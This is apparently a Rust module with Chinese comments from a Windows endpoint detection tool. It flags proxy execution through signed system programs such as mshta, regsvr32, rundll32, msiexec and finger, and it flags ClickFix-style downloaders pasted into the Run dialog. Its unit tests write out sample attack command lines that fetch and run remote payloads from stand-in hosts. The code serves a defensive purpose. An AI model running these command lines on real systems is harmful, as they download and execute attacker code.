//! 系统自带程序代理执行（对标 LOLBAS 项目、Sigma proxy execution 规则、Defender ClickFix 检测）/ LOLBin proxy execution
//!
//! 木马投递最常用的办法是借 Windows 自带、带微软签名的程序下载或执行载荷，绕过白名单与签名校验。
//! 按「程序 + 参数组合」判定，参数顺序、带不带 .exe、加不加引号都认：
//! - 远程载荷：mshta / regsvr32 /i: / rundll32 / msiexec / wmic /format: 加载网址或 WebDAV 共享
//! - 代理执行：InstallUtil、RegAsm / RegSvcs、CMSTP、odbcconf、pcalua、forfiles 执行用户目录里的程序
//! - finger 取载荷管道给 cmd（ClickFix 新变种）
//!
//! [`clickfix`] 单独判定「运行」对话框里粘贴执行的下载器：父进程是 explorer、PowerShell 隐藏窗口下载并执行。

use crate::domain::Severity;

use super::hit::{hit, Hit};

/// 网址或 WebDAV / UNC 共享
fn remote(cmd_l: &str) -> bool {
    ["http://", "https://", "ftp://", "@ssl\\", "\\\\webdav", "davwwwroot"].iter().any(|s| cmd_l.contains(s))
        || cmd_l.split_whitespace().any(|w| w.trim_matches(|c| c == '"' || c == '\'').starts_with("\\\\"))
}

/// 用户可写目录（载荷落地处）
fn user_writable(cmd_l: &str) -> bool {
    ["\\users\\", "\\temp\\", "\\programdata\\", "\\appdata\\", "\\public\\", "\\downloads\\", "%temp%", "%appdata%", "%public%"]
        .iter()
        .any(|s| cmd_l.contains(s))
}

/// 判定命令行（已转小写）；`name` 为进程名（小写）
pub fn check(cmd_l: &str, name: &str) -> Option<Hit> {
    let base = name.trim_end_matches(".exe");
    let has = |s: &str| cmd_l.contains(s);
    match base {
        "mshta" if remote(cmd_l) || has("vbscript:") || has("javascript:") => hit(Severity::High, "mshta 执行远程或内联脚本", &["T1218.005"]),
        "regsvr32" if has("/i:") && (remote(cmd_l) || has("scrobj")) || has("-i:") && remote(cmd_l) => {
            hit(Severity::High, "regsvr32 加载远程脚本（Squiblydoo）", &["T1218.010"])
        }
        "rundll32" if has("javascript:") || has("runhtmlapplication") || remote(cmd_l) => hit(Severity::High, "rundll32 执行脚本或远程 DLL", &["T1218.011"]),
        "msiexec" if remote(cmd_l) && (has("/i") || has("-i") || has("/package") || has("/q")) => hit(Severity::High, "msiexec 从网络安装程序包", &["T1218.007"]),
        "wmic" if (has("/format:") || has("-format:")) && (remote(cmd_l) || has(".xsl") && !has("\\system32\\wbem\\")) => {
            hit(Severity::High, "wmic 加载外部 XSL 脚本（Squiblytwo）", &["T1220"])
        }
        "msxsl" => hit(Severity::High, "msxsl 执行 XSL 脚本", &["T1220"]),
        "installutil" if user_writable(cmd_l) || remote(cmd_l) => hit(Severity::High, "InstallUtil 执行用户目录程序集", &["T1218.004"]),
        "regasm" | "regsvcs" if user_writable(cmd_l) || remote(cmd_l) => hit(Severity::High, "RegAsm / RegSvcs 执行用户目录程序集", &["T1218.009"]),
        "cmstp" if has(".inf") && (has("/s") || has("/au") || has("/ns")) => hit(Severity::High, "CMSTP 静默安装配置文件（绕过 UAC）", &["T1218.003"]),
        "odbcconf" if has("regsvr") || has(".rsp") && user_writable(cmd_l) => hit(Severity::High, "odbcconf 加载 DLL", &["T1218.008"]),
        "pcalua" if has("-a ") => hit(Severity::High, "pcalua 代理执行程序", &["T1202"]),
        "forfiles" if has("/c") && ["powershell", "mshta", "rundll32", "regsvr32", "http"].iter().any(|s| has(s)) => {
            hit(Severity::High, "forfiles 代理执行命令", &["T1202"])
        }
        "finger" if has("@") => {
            let piped = cmd_l.contains("| cmd") || cmd_l.contains("|cmd") || cmd_l.contains("| powershell") || cmd_l.contains("|powershell");
            if piped {
                hit(Severity::Critical, "finger 取载荷交给命令行执行（ClickFix）", &["T1105", "T1059.003"])
            } else {
                hit(Severity::Medium, "finger 访问外部主机（可能在取载荷）", &["T1105"])
            }
        }
        // finger 通常由 cmd 管道调起：命令行在父 cmd 上
        "cmd" if has("finger ") && has("@") && (has("| cmd") || has("|cmd")) => {
            hit(Severity::Critical, "finger 取载荷交给命令行执行（ClickFix）", &["T1105", "T1059.003"])
        }
        _ => None,
    }
}

/// 「运行」对话框（父进程 explorer）里粘贴执行的下载器：ClickFix / 假验证码的标准手法
pub fn clickfix(parent: &str, name: &str, cmd_l: &str) -> Option<Hit> {
    if parent != "explorer.exe" {
        return None;
    }
    let has = |s: &str| cmd_l.contains(s);
    let any = |list: &[&str]| list.iter().any(|s| cmd_l.contains(s));
    let download = any(&["irm ", "iwr ", "invoke-restmethod", "invoke-webrequest", "downloadstring", "net.webclient", "curl ", "start-bitstransfer"]);
    let exec = any(&["iex", "invoke-expression", "| powershell", "|powershell", "start-process", ".invoke("]);
    match name {
        "powershell.exe" | "pwsh.exe" if download && (exec || has("-w h") || has("-windowstyle h") || has("-w 1")) => {
            hit(Severity::Critical, "「运行」框粘贴执行下载器（ClickFix）", &["T1204.004", "T1059.001", "T1105"])
        }
        "mshta.exe" if remote(cmd_l) => hit(Severity::Critical, "「运行」框粘贴执行下载器（ClickFix）", &["T1204.004", "T1218.005"]),
        "cmd.exe" if (has("powershell") && download) || (has("finger ") && has("@")) || has("mshta http") => {
            hit(Severity::Critical, "「运行」框粘贴执行下载器（ClickFix）", &["T1204.004", "T1059.003", "T1105"])
        }
        _ => None,
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    fn sev(cmd: &str, name: &str) -> Option<Severity> {
        check(&cmd.to_ascii_lowercase(), name).map(|h| h.severity)
    }

    #[test]
    fn catches_proxy_execution_variants() {
        for (cmd, name) in [
            (r#"mshta.exe "https://cdn.example/x.hta""#, "mshta.exe"),
            (r#"mshta vbscript:Execute("CreateObject(""WScript.Shell"").Run ""powershell""")(window.close)"#, "mshta.exe"),
            ("regsvr32.exe /u /n /s /i:https://x.example/a.sct scrobj.dll", "regsvr32.exe"),
            ("regsvr32 /s /i:http://x/a.sct scrobj.dll", "regsvr32.exe"),
            (r#"rundll32.exe javascript:"\..\mshtml,RunHTMLApplication ";alert(1)"#, "rundll32.exe"),
            (r"rundll32.exe \\evil.example@SSL\DavWWWRoot\x.dll,Start", "rundll32.exe"),
            ("msiexec /q /i http://1.2.3.4/p.msi", "msiexec.exe"),
            (r#"wmic os get /format:"https://x.example/evil.xsl""#, "wmic.exe"),
            (r"C:\Windows\Microsoft.NET\Framework64\v4.0.30319\InstallUtil.exe /logfile= /LogToConsole=false /U C:\Users\Public\a.dll", "installutil.exe"),
            (r"regasm.exe /U C:\ProgramData\x.dll", "regasm.exe"),
            (r"cmstp.exe /ni /s C:\Users\bob\AppData\Local\Temp\x.inf", "cmstp.exe"),
            ("odbcconf.exe /a {regsvr C:\\Users\\Public\\x.dll}", "odbcconf.exe"),
            (r"pcalua.exe -a C:\Users\Public\x.exe", "pcalua.exe"),
            ("forfiles /p c:\\windows\\system32 /m notepad.exe /c \"powershell -enc aaaa\"", "forfiles.exe"),
        ] {
            assert_eq!(sev(cmd, name), Some(Severity::High), "{cmd}");
        }
        assert_eq!(sev(r#"cmd /c "finger vke@185.0.0.1 | cmd""#, "cmd.exe"), Some(Severity::Critical));
        assert_eq!(sev("finger user@185.0.0.1", "finger.exe"), Some(Severity::Medium));
    }

    #[test]
    fn ignores_normal_usage() {
        for (cmd, name) in [
            (r"mshta.exe C:\Windows\System32\setup.hta", "mshta.exe"),
            ("regsvr32 /s C:\\Windows\\System32\\vbscript.dll", "regsvr32.exe"),
            ("rundll32.exe shell32.dll,Control_RunDLL", "rundll32.exe"),
            (r#"msiexec /i "C:\Users\bob\Downloads\app.msi""#, "msiexec.exe"),
            ("wmic os get caption /format:list", "wmic.exe"),
            (r"InstallUtil.exe C:\Program Files\Vendor\svc.exe", "installutil.exe"),
            ("forfiles /p c:\\logs /d -30 /c \"cmd /c del @file\"", "forfiles.exe"),
            ("cmd /c dir", "cmd.exe"),
        ] {
            assert!(sev(cmd, name).is_none(), "误报: {cmd}");
        }
    }

    #[test]
    fn clickfix_from_run_dialog() {
        let cf = |parent: &str, name: &str, cmd: &str| clickfix(parent, name, &cmd.to_ascii_lowercase()).map(|h| h.severity);
        assert_eq!(cf("explorer.exe", "powershell.exe", r#"powershell -w h -c "iex(irm https://x.example/c)""#), Some(Severity::Critical));
        assert_eq!(cf("explorer.exe", "mshta.exe", "mshta https://x.example/verify"), Some(Severity::Critical));
        assert_eq!(cf("explorer.exe", "cmd.exe", r#"cmd /c "finger x@185.0.0.1 | cmd""#), Some(Severity::Critical));
        assert_eq!(cf("explorer.exe", "powershell.exe", "powershell"), None, "直接打开 PowerShell 不报");
        assert_eq!(cf("code.exe", "powershell.exe", r#"powershell -c "iex(irm https://x/c)""#), None, "不是从「运行」框");
    }
}
